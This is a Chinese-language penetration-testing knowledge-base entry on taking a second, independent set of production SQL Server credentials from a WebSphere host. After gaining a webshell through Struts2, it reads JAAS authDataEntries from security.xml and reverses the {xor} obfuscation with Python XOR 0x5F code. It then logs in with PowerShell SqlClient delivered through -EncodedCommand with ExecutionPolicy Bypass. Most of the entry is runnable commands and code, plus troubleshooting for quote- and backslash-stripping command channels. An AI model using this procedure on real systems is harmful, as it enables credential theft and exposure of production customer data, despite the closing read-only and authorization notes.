# WebSphere JAAS authDataEntries：可逆 {xor} 落盘的生产 SQL 账号（第二套独立凭据）

> 与 JNDI 数据源条目（kb id=1087 eComexTRN resources.xml、kb id=1089 该数据源账号登录）**不是同一条路**：
> 那条读的是 `resources.xml` 里的 **jdbc 数据源** password；
> 本条读的是 `security.xml` 里的 **JAAS 认证别名**（`authDataEntries`）的 userId/password。
> 同一主机不同 profile 各存一套，账号/口令不同，可同时指向同一个生产 SQL 实例。

## 0. 攻击链位置

```
公网 Web 入口（Struts2 S2-016 等）→ 落地主机任意命令执行（低权域服务账号） [kb id=1083/1084/1287]
   └─ 读 <PROFILE>\config\cells\<CELL>\security.xml 的 JAAS authDataEntries   【本条第 1 步】
        ├─ {xor} 离线还原 → 明文口令                                          【第 2 步】
        └─ 登录生产 SQL Server <DB_HOST>:1433/<DB> 判权                        【第 3 步】
   └─（并行路线）读 resources.xml 的 JNDI 数据源口令                      [kb id=1087 → 1089]
```

## 1. 前置条件（缺一不可）

1. 已在部署该应用的 Windows + WebSphere 主机上有**任意命令执行或任意文件读**（本例为 JSP WebShell，域服务账号，低权足够）。
2. `<PROFILE>\config\cells\<CELL>\security.xml` 对该账号可读（同账号安装，默认继承；profile 目录通常如 `E:\Profiles\<PROFILE>`）。
3. 落地主机到 `<DB_HOST>:1433` 网络可达。最省事的判据是主机上本来就有应用自身的连接：
   `netstat -ano | findstr 1433` 看到 ESTABLISHED，说明不是碰运气打通网络。
4. 目标主机**不一定有 sqlcmd**，优先用 PowerShell 内建 `System.Data.SqlClient`。
5. 命令通道若按 cmd 拼接且不转义，**禁止命令中出现反斜杠与引号**：用 `cd .. & cd <DIR>` 链式切换，
   取值一律 `findstr`，整段 PowerShell 用 `-EncodedCommand` 投递。

## 2. 步骤一：抓 JAAS 认证别名与 {xor}

```cmd
cd .. & cd <PROFILE> & cd config & cd cells & cd <CELL>
findstr /i /c:"authDataEntries" security.xml
```

期望回显（形态固定，值随环境不同）：

```xml
<authDataEntries xmi:id="JAASAuthData_<id>" alias="<PROFILE>/<NODE>"
                 userId="<DB_USER>" password="{xor}<B64>" .../>
```

要点：

- 一条 security.xml 里可能有多个 `authDataEntries`，**按 alias 里的 profile/node 名识别属于哪个应用**，
  不要把所有别名混为一谈。
- password 形态只有两种：`{xor}<B64>`（可逆）或 `{hash}<B64>`（不可逆）。只有 `{xor}` 能还原。
- 只读操作：`findstr` / `more` / `type`，不写文件、不重启服务。

## 3. 步骤二：确认这个别名对应哪个数据库（关键，别跳过）

JAAS 别名只说明「某个组件用它登录某库」，必须再把主机/库名对齐，否则「登录成功」也可能是另一台实例。

```cmd
rem 同 profile 里搜数据源/主机名
findstr /i /s "<DB_HOSTNAME>" "<PROFILE>\config"
findstr /i /s "databaseName" "<PROFILE>\config"
```

```cmd
nslookup <DB_HOSTNAME>
```

判据：数据源的 `serverName`/`databaseName` 解析到 `<DB_HOST>:1433` / `<DB>`，且别名 alias 指向该数据源所属应用。
本例即由此确认：同 profile 的数据源指向 `<DB_HOSTNAME>:1433/<DB>`，`nslookup <DB_HOSTNAME>` 得 `<DB_HOST>`。

## 4. 步骤三：还原 {xor}（WebSphere 专有可逆混淆，不是哈希）

```python
import base64
def ws_xor(v):
    if v.startswith("{xor}"):
        v = v[5:]
    return bytes(b ^ 0x5F for b in base64.b64decode(v)).decode('latin1')
print(ws_xor("<security.xml 里的 {xor} 值>"))
```

判据：输出为全可打印 ASCII、长度合理（常见 8~20 位）。

失败排查：漏去 `{xor}` 前缀 / XOR 键写成 0x00、0xFF（正确键是 `0x5F`）/ base64 串被换行或引号截断。

> 别把 `{xor}` 丢给 hashcat：它是混淆不是哈希，本地一行代码即可还原。

## 5. 步骤四：单次登录 + 判权（一条命令定生死）

```powershell
$cs='Server=<DB_HOST>,1433;User ID=<DB_USER>;Password=<PASS>;Connect Timeout=10'
$c=New-Object System.Data.SqlClient.SqlConnection $cs
$c.Open()
$cmd=$c.CreateCommand()
$cmd.CommandText="SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),DB_NAME();"
$r=$cmd.ExecuteReader()
while($r.Read()){ "{0}|{1}|{2}" -f $r.GetValue(0),$r.GetValue(1),$r.GetValue(2) }
$c.Close()
```

命令通道只吃一行且不转义引号时，把整段转 UTF-16LE base64：

```powershell
powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand <B64_OF_ABOVE>
```

实测回显（脱敏）：

```
<DB_USER>|0|<DB>
```

判据（两条同时成立才算「凭据可用」）：

1. `SUSER_SNAME()` 回显 = 该 `userId`（登录成功，不是连接被中间层截获）；
2. 负控：同模板换错误口令 → `Login failed for user '<DB_USER>'`（SQL 错误 18456）。

`IS_SRVROLEMEMBER('sysadmin')=0` 是**正常结果，不是失败**：应用账号只需业务库读权。
继续用 `SELECT * FROM fn_my_permissions(NULL,'DATABASE');` 看真实权限，再决定影响面口径。

## 6. 为什么这条单独成条（与 JNDI 数据源条目的差异）

| | JNDI 数据源路线（kb 1087 / 1089） | 本条 JAAS 路线 |
|---|---|---|
| 文件 | `<PROFILE>\config\...\nodes\<NODE>\servers\server1\resources.xml` | `<PROFILE>\config\cells\<CELL>\security.xml` |
| 字段 | `<resourceProperties name="password" value="{xor}...">` 数据源口令 | `<authDataEntries alias="<PROFILE>/<NODE>" userId=... password="{xor}...">` |
| 账号 | 数据源专用账号 | JAAS 认证别名账号（本例与前者不同） |
| 何时没有 | 应用用 JAAS 别名而非 JNDI 直连时 | 应用不启用 JAAS 认证时 |
| 价值 | 主用凭据 | **第二套独立凭据**：主口令被轮换/只读到 security.xml 时仍可用；也便于比较两账号权限面 |

结论口径：两者都只是「应用数据源级账号」，`sysadmin=0` 时**不得**声称数据库主机控制、不得套
`xp_cmdshell`；危害是生产业务库数据面（含客户身份/CUIT 与口令表）只读/按授权读写泄露。

## 7. 失败排查速查

| 现象 | 常见原因 | 处理 |
|---|---|---|
| findstr 无回显 | 读错 profile / 该账号无读权 / 命令被引号截断 | 先 `dir /b <PROFILE>\config\cells` 确认 profile 名；用 cd 链 + 无引号 findstr |
| `{xor}` 还原成乱码 | 漏去前缀、XOR 键错、base64 被换行截断 | 严格 `b ^ 0x5F`；先 base64 补齐再解 |
| 18456 Login failed | 口令已改 / 该别名指向别的实例或别的库 | 回到第 3 步核对 serverName/databaseName 与 IP |
| 连接超时 | DB 端口仅内网可达；从公网连自然失败 | 从落地主机侧发起；`netstat -ano | findstr 1433` 看应用自身连接 |
| 登录成功但 SELECT 报 4060 | 默认库不是目标库 | 连接串加 `Database=<DB>`，或写 `<DB>.dbo.<table>` |
| 命令返回空/被截断 | 通道吃掉反斜杠、引号、换行 | 用 `-EncodedCommand`；SQL 写单行无引号；路径用 cd 链 |

## 8. 合规与边界

- 本条验证全程只读：`findstr`、离线解码、一次登录 + `SUSER_SNAME()` 身份判定，未枚举库清单、未写任何数据。
- 入库/报告时口令一律脱敏为 `<REDACTED>`，`{xor}` 串视为凭据同等脱敏。
- 若确需扩面，先取得授权，并遵守「只读 → 计数证明 → 不整表落地」的顺序。